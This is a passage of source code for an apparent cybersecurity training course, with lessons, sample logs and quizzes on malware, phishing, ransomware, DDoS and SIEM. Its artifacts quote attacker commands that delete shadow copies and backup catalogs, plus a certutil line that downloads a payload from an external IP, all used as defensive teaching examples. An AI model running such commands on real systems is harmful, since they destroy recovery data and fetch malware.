        <p>Malware classes are defined by what the code does, not its filename. Trojan: masquerades as legitimate software to get itself executed. Virus: attaches to host files. Worm: self-propagates across networks with no user action; twelve more hosts infected within the hour is the worm signature. RAT: interactive remote control for an operator. Ransomware: encrypts and extorts. Loader or dropper: fetches and installs the next stage. Rootkit: hides below the OS. Botnet: enrolled nodes awaiting commands. Modern intrusions blend several at once.</p>
        <h4>The early kill chain</h4>
        <p>A typical chain: a phish or malicious download delivers a dropper; the dropper writes a payload to a user-writable path, often borrowing a system name (<code>svchost32.exe</code> in <code>AppData</code>, or a double extension like <code>invoice.pdf.exe</code>); persistence is established through Run keys, services, scheduled tasks or WMI subscriptions; C2 beacons out, commonly over 443; then reconnaissance and lateral movement. Each step leaves telemetry, and Sysmon process, network and registry events line up into that story.</p>
        <h4>Living off the land</h4>
        <ul>
        <li>Attackers run signed, trusted binaries, <code>powershell.exe</code>, <code>certutil.exe</code>, <code>wmic.exe</code>, <code>rundll32.exe</code>, instead of dropping custom tools: fewer artifacts, indistinguishable from admin work.</li>
        <li>Classic patterns: encoded command lines (<code>-enc</code>), downloads via <code>certutil -urlcache</code>, script delivery through <code>mshta</code>.</li>
        <li>Countermeasure: baseline what normal administration looks like per host role, then alert on deviation.</li>
        </ul>
        <h4>Mistakes and exam traps</h4>
        <ul>
        <li>Killing the process without removing persistence: it returns at next logon, as the artifact's Run key shows. Remove the mechanism, not just the binary.</li>
        <li>Trusting names: <code>svchost.exe</code> belongs in <code>System32</code>; the same name in <code>AppData</code> is impersonation.</li>
        <li>Reimaging before chain analysis destroys the evidence needed to find patient zero and the entry vector.</li>
        </ul>
      <p>Other persistence locations worth sweeping: scheduled tasks, services, WMI event subscriptions, startup folders, and abuse of office templates or browser extensions. When validating a cleanup, reboot the host and confirm none of those locations still reference the removed binary before declaring it clean, because a single surviving mechanism brings the whole chain back.</p>
      </div>`,
      simple: { title: "Kill chain", svg: `<svg viewBox="0 0 720 140" xmlns="http://www.w3.org/2000/svg"><rect x="60" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="140" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">DROPPER</text><line x1="220" y1="70" x2="280" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="280,70 270,65 270,75" fill="hsl(217 32% 30%)"/><rect x="280" y="35" width="160" height="70" fill="none" stroke="hsl(142 76% 36%)"/><text x="360" y="74" text-anchor="middle" fill="hsl(142 76% 36%)" font-family="monospace" font-size="14">PERSIST</text><line x1="440" y1="70" x2="500" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="500,70 490,65 490,75" fill="hsl(217 32% 30%)"/><rect x="500" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="580" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">C2</text></svg>` },
      artifact: {
        caption: "Sysmon excerpt, host WS-4412 (UTC)",
        type: "log",
        body: `EventID=1  ProcessCreate  2026-12-24T03:11:02Z\nParentImage: C:/Users/rlee/Downloads/invoice_scan.pdf.exe\nImage:       C:/Users/rlee/AppData/Roaming/svchost32.exe\n<span class="cm"># fake system name, user-writable dir, double extension</span>\n\nEventID=3  NetworkConnect  03:11:09Z\nsvchost32.exe -&gt; 185.220.101.44:443   <span class="cm"># periodic beacon</span>\n\n<span class="hl">EventID=13 RegistrySet  03:11:10Z\nTargetObject: HKCU/Software/Microsoft/Windows/CurrentVersion/Run/OneDriveSync\nDetails: C:/Users/rlee/AppData/Roaming/svchost32.exe</span>`,
        notes: `<p><span class="an">Read</span>The chain reads: user-executed dropper → payload in a user-writable path borrowing a system name → external beacon → <strong>Run-key persistence</strong>. Kill the process without removing the <code>Run</code> value and it returns at next logon.</p>`,
      },
      diagram: { title: "Typical intrusion chain in five steps", svg: `<svg viewBox="0 0 720 180" xmlns="http://www.w3.org/2000/svg"><rect x="20" y="70" width="115" height="50" fill="none" stroke="hsl(217 32% 30%)"/><text x="77" y="92" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">phish / iso exe</text><text x="77" y="108" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">initial access</text><line x1="135" y1="95" x2="165" y2="95" stroke="hsl(217 32% 30%)"/><polygon points="165,95 155,90 155,100" fill="hsl(217 32% 30%)"/><rect x="165" y="70" width="115" height="50" fill="none" stroke="hsl(217 32% 30%)"/><text x="222" y="92" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">payload in</text><text x="222" y="108" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">%APPDATA%</text><line x1="280" y1="95" x2="310" y2="95" stroke="hsl(217 32% 30%)"/><polygon points="310,95 300,90 300,100" fill="hsl(217 32% 30%)"/><rect x="310" y="70" width="115" height="50" fill="none" stroke="hsl(142 76% 36%)"/><text x="367" y="92" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">Run key</text><text x="367" y="108" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">persistence</text><line x1="425" y1="95" x2="455" y2="95" stroke="hsl(217 32% 30%)"/><polygon points="455,95 445,90 445,100" fill="hsl(217 32% 30%)"/><rect x="455" y="70" width="115" height="50" fill="none" stroke="hsl(217 32% 30%)"/><text x="512" y="92" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">C2 beacon</text><text x="512" y="108" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">:443 egress</text><line x1="570" y1="95" x2="600" y2="95" stroke="hsl(217 32% 30%)"/><polygon points="600,95 590,90 590,100" fill="hsl(217 32% 30%)"/><rect x="600" y="70" width="100" height="50" fill="none" stroke="hsl(217 32% 30%)"/><text x="650" y="92" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">lateral /</text><text x="650" y="108" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">exfil</text></svg>` },
      recall: `Behavior defines class: trojan = deception, worm = self-spread, RAT = interactive control, loader = stage-2 fetch. Persistence beats process-killing — remove the mechanism, not just the binary.`,
      quiz: [
        { q: "Which artifact event is persistence, and what happens if you only terminate the process?", o: ["EventID=3 — the beacon stops and the infection dies with it", "EventID=13 — the Run key respawns svchost32.exe at next logon", "EventID=1 — the parent re-executes on a timer", "None — user-writable payloads cannot persist"], a: 1, why: "The HKCU Run value re-launches the binary every logon; remediation must delete it, not just the process." },
        { q: "One host is infected; twelve more are within the hour, with no user interaction anywhere. Classification?", o: ["Trojan — the doubling rate indicates successful social engineering", "Worm — propagation without user action is the defining behavior", "RAT — interactive control spreads laterally through shared drives", "Loader — stage-2 downloads spread via network shares"], a: 1, why: "Self-propagation without user action defines the worm class; trojans and RATs need a user or an operator at the wheel." },
        { q: "Why do attackers run powershell.exe, wmic.exe and certutil.exe instead of custom binaries?", o: ["They bypass the need for initial access entirely", "Signed, trusted binaries blend into normal operations — living-off-the-land avoids dropping detectable files", "They execute at kernel privilege by default", "They are excluded from EDR telemetry licensing"], a: 1, why: "Abusing trusted, signed tools hides among normal admin work; custom binaries are additional artifacts defenders can fingerprint." },
      ],
    },

    {
      id: "phishing", title: "Phishing & social engineering", mins: 6,
      intro: `<p>Phishing is pretext engineering at scale; spear-phishing adds research; BEC skips links entirely and asks for a wire or W-2s from a trusted-looking executive. Authentication headers — SPF, DKIM, DMARC — tell you whether the sender's infrastructure story holds.</p>`,
      explain: `<div class="explain">
        <h4>The spectrum of social engineering</h4>
        <p>Mass phishing: a broad lure with a credential page or malicious attachment. Spear-phishing: researched and personalized, aimed at one person. Whaling: executives as targets. BEC: no link at all, a plausible message from a "CEO" or a vendor requesting a wire or W-2s; because it abuses process trust, it can pass every technical check. Vishing and smishing move the lure to phone calls and SMS. The common engine is urgency, plus authority, plus a plausible pretext.</p>
        <h4>Authentication headers</h4>
        <p>SPF publishes which IPs may send for a domain. DKIM signs the message so content and sender domain are verifiable. DMARC aligns the visible From domain with those checks and sets policy: <code>p=none</code> (log only), <code>p=quarantine</code>, or <code>p=reject</code>. Authentication proves the domain authorized the sender; it says nothing about whether the request inside is legitimate. BEC rides legitimate, authenticated mail.</p>
        <h4>Tells worth teaching users</h4>
        <ul>
        <li>Reply-To on a different domain than the visible sender: the harvest-and-reply pattern.</li>
        <li>False urgency and deadlines, unusual payment channels, and last-minute bank-detail changes.</li>
        <li>Lookalike domains (rn for m, hyphenated additions), short links hiding destinations, and freshly issued TLS certificates on the landing page.</li>
        </ul>
        <h4>Mistakes and exam traps</h4>
        <ul>
        <li>Trusting a passing SPF as legitimacy: it authenticates infrastructure, not intent.</li>
        <li><code>p=none</code> comfort: failures are logged, not blocked, so the message lands anyway.</li>
        <li>After a credential phish: reset the password, revoke sessions and tokens, and check MFA re-enrollment and mailbox forwarding. Forwarding rules are the persistence that outlives a password reset.</li>
        <li>Exam trap: the control that catches bank-detail-change BEC is out-of-band verification via a previously known number, not stricter headers.</li>
        </ul>
      <p>Program side: report buttons that feed the SOC cut minutes off detection, and simulated phishing with coaching measurably lowers click rates, though it never reaches zero and is a hedge, not a control you can certify. DMARC rollout itself is staged: publish p=none with reporting, read the aggregate reports for legitimate third-party senders, bring them into alignment, then move to quarantine and finally reject.</p>
      </div>`,
      simple: { title: "Sender auth", svg: `<svg viewBox="0 0 720 140" xmlns="http://www.w3.org/2000/svg"><rect x="60" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="140" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">EMAIL</text><line x1="220" y1="70" x2="280" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="280,70 270,65 270,75" fill="hsl(217 32% 30%)"/><rect x="280" y="35" width="160" height="70" fill="none" stroke="hsl(142 76% 36%)"/><text x="360" y="74" text-anchor="middle" fill="hsl(142 76% 36%)" font-family="monospace" font-size="14">DMARC</text><line x1="440" y1="70" x2="500" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="500,70 490,65 490,75" fill="hsl(217 32% 30%)"/><rect x="500" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="580" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">INBOX</text></svg>` },
      artifact: {
        caption: "suspicious message: auth results + headers",
        type: "log",
        body: `Authentication-Results: mx.corp.io; spf=fail (domain of\n  corp-billing.com does not designate 203.0.113.77 as permitted sender)\n  <span class="err">dkim=none</span> dmarc=fail (p=none) header.from=corp-billing.com\nFrom: "Corp Payroll" &lt;payroll@corp-billing.com&gt;\nReply-To: <span class="err">payroll.dept@billing-portal.co</span>\nSubject: URGENT - verify W-2 details before 17:00 today\n\nBody: click hxxps://corp-billing.com/verify (resolves to 203.0.113.77,\n  TLS cert issued yesterday to billing-portal.co)`,
        notes: `<p><span class="an">Read</span>Three independent tells: <strong>SPF fail</strong> (sending IP not authorized), <strong>no DKIM</strong>, and a <strong>Reply-To on a different domain</strong> — the harvest-and-reply pattern. DMARC <code>p=none</code> means failure is logged, not acted on, so the message landed anyway.</p>`,
      },
      recall: `SPF authorizes sending IPs, DKIM signs content, DMARC aligns and enforces. A lookalike Reply-To and false urgency are social-engineering tells that headers alone never catch.`,
      quiz: [
        { q: "Which artifact field most directly explains why the message reached the inbox despite failing authentication?", o: ["spf=fail — the IP is unknown to corp-billing.com", "dmarc=fail (p=none) — the policy requests no action, so failure is logged rather than blocked", "dkim=none — unsigned mail is always delivered", "The Reply-To mismatch, which bypasses MX lookups"], a: 1, why: "With p=none the receiver quarantines or rejects nothing; p=quarantine or p=reject is what turns failure into action." },
        { q: "A BEC email asks an AP clerk to change a vendor's bank details — no link, no attachment, and it passes SPF/DKIM/DMARC. Which control catches it?", o: ["Stricter DMARC alignment on the executive's domain", "Out-of-band verification of bank-detail changes via a previously known phone number", "URL rewriting and sandbox detonation of all attachments", "Disabling HTML rendering in the mail client"], a: 1, why: "BEC abuses process trust, not infrastructure; authentication passes because the sender is real. Process verification is the countermeasure." },
        { q: "A user reports entering credentials on a fake page 20 minutes ago. First correct actions?", o: ["Wipe and reimage the laptop before touching the account", "Reset the password, revoke active sessions and tokens, check for MFA changes and forwarding rules", "Block the sender's domain at the mail gateway only", "Wait for authentication logs to confirm compromise before changing anything"], a: 1, why: "Assume harvested creds are in use: rotate, terminate sessions, and check persistence settings like forwarding and MFA re-enrollment." },
      ],
    },

    {
      id: "ransomware", title: "Ransomware & extortion economics", mins: 6,
      intro: `<p>Modern ransomware is a business: gain access (often bought from an access broker), escalate, steal data, then encrypt and double-extort — pay, or we publish. Defenses that change the economics: tested offline backups, contained blast radius, and closing the initial-access vector.</p>`,
      explain: `<div class="explain">
        <h4>The extortion kill chain</h4>
        <p>Modern ransomware is an industry. Access brokers sell footholds (phished credentials, unpatched VPN CVEs); operators recon, escalate to domain admin and map the backups; data is exfiltrated to a leak site as leverage; shadow copies and backup catalogs are deleted (<code>vssadmin delete shadows /all</code>, <code>wbadmin delete catalog</code>); then encryption runs, a ransom note sets a deadline, and double extortion applies: pay, or we publish. Every phase is a defensive opportunity; the earlier the chain is broken, the cheaper the incident.</p>
        <h4>Backups that survive</h4>
        <p>The 3-2-1-1-0 rule: three copies, two different media, one off-site, one offline or immutable, zero errors in verified restore tests. Isolation is the point. An attacker holding domain admin reaches anything the domain can authenticate to, including domain-joined NAS devices with cached credentials. Offline or immutable copies under separate credentials, plus scheduled restore drills, are what turn "we have backups" into "we can recover".</p>
        <h4>Response order</h4>
        <ul>
        <li>Contain first: isolate segments, disable compromised accounts, preserve evidence including the ransom note and event logs.</li>
        <li>Never restore in place while the attacker may hold standing access. Rebuild clean, rotate credentials including <code>krbtgt</code> twice, verify backup integrity, then restore.</li>
        <li>Paying is a business decision with no guarantee: data may be incomplete or resold, leak-site claims must be verified, and reporting obligations still apply.</li>
        </ul>
        <h4>Mistakes and exam traps</h4>
        <ul>
        <li>Backups on the same domain with cached credentials: re-encryption is one credential away.</li>
        <li>Relying on Volume Shadow Copies alone: operators delete them first, and the artifact's event log proves it.</li>
        <li>Exam trap: exfiltration-before-encryption means restoring does not end the leverage; stolen data is the second hostage.</li>
        <li>Root cause unpatched: an unpatched VPN concentrator without MFA is the recurrence story.</li>
        </ul>
      <p>Detection before encryption: mass file-modification events, shadow-copy deletion commands and unusual SMB egress are early, loud signals. A detection that fires at encryption has already lost; tuning coverage for the preparation phase, while the operator is still quiet, is where ransomware incidents are actually won.</p>
      </div>`,
      simple: { title: "3-2-1-1-0", svg: `<svg viewBox="0 0 720 140" xmlns="http://www.w3.org/2000/svg"><rect x="60" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="140" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">COPIES</text><line x1="220" y1="70" x2="280" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="280,70 270,65 270,75" fill="hsl(217 32% 30%)"/><rect x="280" y="35" width="160" height="70" fill="none" stroke="hsl(142 76% 36%)"/><text x="360" y="74" text-anchor="middle" fill="hsl(142 76% 36%)" font-family="monospace" font-size="14">OFFLINE</text><line x1="440" y1="70" x2="500" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="500,70 490,65 490,75" fill="hsl(217 32% 30%)"/><rect x="500" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="580" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">TESTED</text></svg>` },
      artifact: {
        caption: "fileserver S:/ evidence at discovery",
        type: "log",
        body: `S:/finance&gt; dir /b\nHELP_DECRYPT.txt\nFY2026_Q4_forecast.xlsx.<span class="hl">lck</span>\nvendors_master.xlsx.lck\npayroll_december.xlsx.lck\n\n# HELP_DECRYPT.txt (excerpt)\nFiles encrypted with AES-256; key wrapped with RSA-2048.\nPay 0.35 BTC within 72h or data is published on our leak site.\n\n# Windows Security eventlog (same window)\n<span class="err">4688  vssadmin delete shadows /all /quiet</span>\n<span class="err">4688  wbadmin delete catalog -quiet</span>`,
        notes: `<p><span class="an">Read</span>The <code>.lck</code> renames show encryption finished before discovery; <code>vssadmin delete shadows</code> proves the operator <strong>destroyed local shadow copies</strong> — on-host recovery is gone, leaving only external backups. The leak-site note is a claim to verify, not a fact to trust.</p>`,
      },
      recall: `Extortion economics: steal first, encrypt second, leverage both. Shadow-copy deletion is standard tradecraft — only isolated, immutable, tested backups survive the operator.`,
      quiz: [
        { q: "What do the two 4688 lines in the artifact tell you about recovery options?", o: ["Backups ran successfully just before encryption began", "Local shadow copies and backup catalogs were deleted — local restore paths are gone", "The attackers encrypted the event log itself", "The AES-256 keys were stored in the deleted catalog"], a: 1, why: "vssadmin/wbadmin deletion is deliberate destruction of recovery state; the remaining options are external backups or negotiation." },
        { q: "Why do ransomware operators exfiltrate data before encrypting?", o: ["Exfiltration generates the encryption keys", "Double extortion: paying no longer guarantees secrecy, so stolen data is leverage even against restored backups", "Encryption raises packet loss, so bulk data moves first", "Cyber-insurance policies require proof of data theft"], a: 1, why: "Exfiltration-before-encryption converts 'we have backups' from a defense into half a defense — publication pressure remains." },
        { q: "Which backup design survives an attacker who obtained domain-admin rights?", o: ["Nightly backups on a NAS joined to the same domain with cached domain credentials", "Offline or immutable copies under separate credentials, with scheduled restore tests", "Full backups to the same file server for the fastest restores", "Replication to a second site across the existing domain trust"], a: 1, why: "Domain-admin compromise reaches anything the domain can authenticate to; isolation in credentials and connectivity is what backups need to be restorable." },
      ],
    },

    {
      id: "ddos", title: "DoS, DDoS & availability attacks", mins: 6,
      intro: `<p>Availability attacks exhaust a resource — bandwidth, connection tables, CPU — from one host (DoS) or many (DDoS). Reflection and amplification rent third parties to multiply traffic. Mitigation is architectural: absorb (anycast, scrubbing), filter (rate limits), and keep state minimal (SYN cookies).</p>`,
      explain: `<div class="explain">
        <h4>What availability attacks exhaust</h4>
        <p>Denial of service consumes a finite resource: bandwidth (volumetric floods), connection state (SYN floods fill the half-open table), or CPU and application logic (slowloris, expensive search queries). One host is DoS; many coordinated hosts are DDoS. The attacker's economics favor asymmetry: rent more traffic than the victim can absorb, for less than the victim's defense costs.</p>
        <h4>Amplification and reflection</h4>
        <p>With UDP-based services such as DNS, NTP and memcached, an attacker spoofs the victim's address as the source and sends small queries to many open servers, which reply to the victim with responses far larger than the queries. DNS amplification can multiply traffic dozens of times, so the botnet's output is multiplied through third parties. Countermeasures: egress anti-spoofing (BCP 38) breaks the spoofing, response-rate limiting on resolvers shrinks the multiplier, and closing open resolvers removes the reflectors.</p>
        <h4>Mitigation architecture</h4>
        <ul>
        <li>Absorb: anycast spreads the flood across many sites, and upstream scrubbing centers clean traffic before it reaches the origin.</li>
        <li>Filter: rate limits, geoblocking and per-source limits; CDN and WAF services front the origin.</li>
        <li>Stay stateless where possible: SYN cookies answer handshakes without per-connection state, defending the half-open table.</li>
        <li>Blackholing: the ISP drops all traffic to the target. The attack stops because everything stops; a blunt availability trade and a last resort.</li>
        </ul>
        <h4>Mistakes and exam traps</h4>
        <ul>
        <li>Buying bandwidth alone: volumetric attacks scale past single-site capacity. Absorption is architectural.</li>
        <li>Aggressive geoblocking that blocks real customers. Measure before you block.</li>
        <li>Exam trap: conntrack <code>SYN_SENT</code> near the table limit with <code>SYN cookies: on</code> means the state table is what breaks, and the countermeasure is already active.</li>
        </ul>
      <p>Attack-pattern notes: application-layer floods are cheap and target logic, such as login endpoints, search and expensive queries, so rate-limit by session and validate at the application tier, not just at the edge. Keep a runbook with the upstream provider's scrubbing activation path and current contacts, because activating it mid-incident is the wrong moment to discover the portal credentials belong to someone who left.</p>
      </div>`,
      simple: { title: "Absorb upstream", svg: `<svg viewBox="0 0 720 140" xmlns="http://www.w3.org/2000/svg"><rect x="60" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="140" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">FLOOD</text><line x1="220" y1="70" x2="280" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="280,70 270,65 270,75" fill="hsl(217 32% 30%)"/><rect x="280" y="35" width="160" height="70" fill="none" stroke="hsl(142 76% 36%)"/><text x="360" y="74" text-anchor="middle" fill="hsl(142 76% 36%)" font-family="monospace" font-size="14">SCRUB</text><line x1="440" y1="70" x2="500" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="500,70 490,65 490,75" fill="hsl(217 32% 30%)"/><rect x="500" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="580" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">ORIGIN</text></svg>` },
      artifact: {
        caption: "edge: netflow + conntrack during incident",
        type: "table",
        body: `# netflow top talkers, 60s window 09:14-09:15\nsrc                proto  flows    note\n<span class="err">198.51.100.0/24    tcp    41,208   SYN only, handshake never completes</span>\n203.0.113.0/24     udp    38,991   src 1234 -&gt; dst 53 (DNS amplification)\n\n# conntrack table\nSYN_SENT    61,204   <span class="err"># approaching table limit 65,536</span>\nESTABLISHED  3,118\n\n# mitigation state\nSYN cookies: on    anycast /24: advertised    scrubbing RTT: 12ms`,
        notes: `<p><span class="an">Read</span>The TCP story is a <strong>SYN flood filling the half-open table</strong> — SYN cookies help because they keep no per-connection state. The UDP story is DNS amplification: spoofed sources, small query in, large answer out toward the victim.</p>`,
      },
      diagram: { title: "Scrubbing before origin", svg: `<svg viewBox="0 0 720 180" xmlns="http://www.w3.org/2000/svg"><rect x="20" y="55" width="170" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="105" y="82" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">botnet / amplifiers</text><text x="105" y="100" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">udp 53, 123 reflection</text><line x1="190" y1="90" x2="250" y2="90" stroke="hsl(217 32% 30%)"/><polygon points="250,90 240,85 240,95" fill="hsl(217 32% 30%)"/><rect x="250" y="55" width="170" height="70" fill="none" stroke="hsl(142 76% 36%)"/><text x="335" y="82" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">anycast scrubbing</text><text x="335" y="100" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">filter + rate limit</text><line x1="420" y1="90" x2="480" y2="90" stroke="hsl(217 32% 30%)"/><polygon points="480,90 470,85 470,95" fill="hsl(217 32% 30%)"/><rect x="480" y="55" width="150" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="555" y="82" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">origin (VIP /24)</text><text x="555" y="100" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">SYN cookies on</text></svg>` },
      recall: `Floods exhaust state or bandwidth; amplification multiplies botnet output through third parties. Absorb with anycast and scrubbing, filter with rate limits, and design stateless where possible.`,
      quiz: [
        { q: "SYN_SENT sits at 61,204 against a 65,536 limit. What breaks first, and which artifact line shows the countermeasure is already active?", o: ["Router memory; the line 'scrubbing RTT: 12ms'", "The half-open connection table — new legitimate connections are refused; the line 'SYN cookies: on'", "The DNS resolver; the line 'anycast /24: advertised'", "Upstream bandwidth; the line 'ESTABLISHED 3,118'"], a: 1, why: "SYN floods exhaust the state table; SYN cookies answer handshakes statelessly, keeping capacity for legitimate traffic." },
        { q: "Why is DNS amplification attractive to attackers?", o: ["DNS resolvers always respond over TCP, multiplying the traffic", "Open resolvers reply to a spoofed source with responses many times larger than the query, multiplying botnet output", "DNS traffic bypasses rate limiting by protocol design", "Amplification floods cannot be filtered at network edges"], a: 1, why: "The asymmetry (small query, large response) plus spoofing turns each bot packet into many bytes at the victim; BCP 38 anti-spoofing and response-rate limiting blunt it." },
        { q: "Your ISP offers to blackhole the attacked /32. What is the trade-off?", o: ["Blackholing filters only the attacking prefixes and leaves legitimate traffic intact", "Blackholing drops ALL traffic to that destination — availability is lost along with the attack", "Blackholing requires SYN cookies enabled at the origin first", "Blackholing only works against UDP floods"], a: 1, why: "A blackhole is a blunt availability trade: the attack stops mattering because nothing gets through. Prefer scrubbing when uptime matters." },
      ],
    },

    ],

    challenge: [
      { q: "EDR alerts certutil.exe -urlcache -f http://185.x/psh.exe launched from an archive on a marketing laptop. Classification and next step?", o: ["Worm — quarantine the subnet immediately", "LOLBin-based loader fetch — investigate the parent process and persistence before wiping", "Trojan — restore the host from last night's backup", "False positive — certutil is an administrator tool only"], a: 1, why: "certutil downloading executables is a classic LOLBin loader pattern; chain analysis (parent, persistence, egress) comes before reimaging." },
      { q: "A wire-transfer request shows clean authentication and asks for urgency. What have the headers proven, and what catches this?", ctx: `spf=pass dkim=pass dmarc=pass header.from=ceo.corp.io\nReply-To: ceo.office.mail@corp-hq-finance.co`, o: ["Authentication proves the CEO sent it — process the wire", "Authentication proves the domain authorized the sender, not the request's legitimacy — verify out-of-band via a known contact", "DMARC p=reject would have blocked this message", "Passing DKIM proves the body was not modified"], a: 1, why: "BEC lives inside legitimate authentication; process controls (out-of-band verification) are the only control aimed at the request itself." },
      { q: "Ransomware hits at 02:00. Your backup is last night's copy on a domain-joined NAS with cached domain credentials, and the attacker still holds the domain. Restore plan?", o: ["Restore in place after resetting one administrator password", "Isolate: restore to a clean segment, verify backup integrity, rotate all credentials including KRBTGT before rejoining the domain", "Pay the ransom to obtain the decryptor first", "Restore from the NAS directly since it replicated all night"], a: 1, why: "Held domain credentials and a domain-joined backup mean re-encryption is one credential away; isolation plus full credential rotation is the durable order." },
      { q: "Mirror-port capture shows 40,000 flows per second of 'udp src 198.51.100.7:53 dst 10.0.0.5:41000 len 4092' toward one VIP. Attack and first mitigation?", o: ["SYN flood — enable SYN cookies at the load balancer", "DNS amplification reflection — filter/rate-limit spoofed source-port-53 traffic and engage upstream scrubbing", "Slowloris — raise connection timeouts", "DNS cache poisoning — enable DNSSEC validation"], a: 1, why: "Unsolicited large UDP replies from port 53 are reflection/amplification signatures; anti-spoof filtering and upstream scrubbing act before the VIP does." },
      { q: "Post-ransomware RCA: initial access was an unpatched VPN CVE, no MFA on the concentrator. Which two actions most reduce recurrence?", o: ["More SIEM dashboards and a weekly security newsletter", "A patch SLA on edge devices plus phishing-resistant MFA on VPN access", "A new EDR contract and an annual penetration test", "Disabling split tunneling and raising account lockout thresholds"], a: 1, why: "Close the actual entry vector (unpatched edge + single factor); dashboards, contracts and lockout tweaks do not touch it." },
    ],
  },

  /* ---------------- secops ---------------- */
  {
    id: "secops", title: "Security Operations & Incident Response", code: "SOC",
    skill: "Read a SIEM correlation or alert queue, prioritize by impact and confidence, and run the NIST 800-61 phases and playbook metrics in order.",
    blurb: "Log pipelines, triage decisions, the IR lifecycle and playbooks that measure themselves.",
    tags: "siem logging correlation triage soc alerts nist 800-61 incident response containment eradication playbook soar mtta mttr",
    subs: [

    {
      id: "siem", title: "Logging & SIEM fundamentals", mins: 6,
      intro: `<p>A SIEM centralizes logs, normalizes them to shared fields, correlates events across sources and retains them for investigation. Its value is bounded by coverage and clock sync — an unparsed or unsynchronized source is invisible to detection no matter how loud the console is.</p>`,
      explain: `<div class="explain">
        <h4>What a SIEM actually does</h4>
        <p>Four jobs: centralize logs from endpoints, network, cloud and identity; normalize them to shared fields (host, user, process, action) so queries work across vendors; correlate events across sources and time into detections; retain data for investigation and compliance. The console is the smallest part. Coverage and data quality are the product.</p>
        <h4>Coverage and clock discipline</h4>
        <p>Detections are only as good as the sources feeding them. Priority order by signal: identity events (logons, MFA changes, privilege grants), endpoint process and file telemetry, perimeter and proxy logs, then cloud audit trails. Every source needs NTP-synchronized clocks: a firewall logging twenty minutes behind endpoints silently breaks time-window correlation rules, like a seven-second process-to-C2 pairing, and corrupts timelines. Unparsed sources are invisible no matter how loud the console is, so parse coverage belongs in monitoring.</p>
        <h4>From logs to detection</h4>
        <ul>
        <li>Correlation example: encoded PowerShell (<code>-enc</code>), a network logon, and an outbound flow to a suspicious IP, one host, seconds apart. No single log tells that story.</li>
        <li>Retention: hot and searchable for 30 to 90 days, cold for a year or more; investigations reach back further than you expect.</li>
        <li>Detection engineering is iterative: ship rules, measure precision, tune, and document every suppression decision.</li>
        </ul>
        <h4>Mistakes and exam traps</h4>
        <ul>
        <li>The ingest-everything SIEM that becomes shelfware: value is correlated detections, not terabytes stored.</li>
        <li>Missing server-side EDR and file-object access auditing (event 4663): exactly the events ransomware announces itself with.</li>
        <li>Trusting vendor content untuned: default rules match generic environments, not your estate.</li>
        <li>Exam trap: decode encoded command lines. <code>-enc</code> hides intent from casual review; it does not disable logging.</li>
        </ul>
      <p>Cost and signal trade-off: not every source deserves hot retention, and ingestion pricing drives architecture, so tier deliberately (identity and endpoint hot, everything else warm or cold) rather than uniformly. Health-monitor the pipeline itself: source last-event timestamps, parse-failure rates and collector heartbeats belong on a dashboard, because a silently stopped collector looks exactly like a quiet network until you need the logs.</p>
      </div>`,
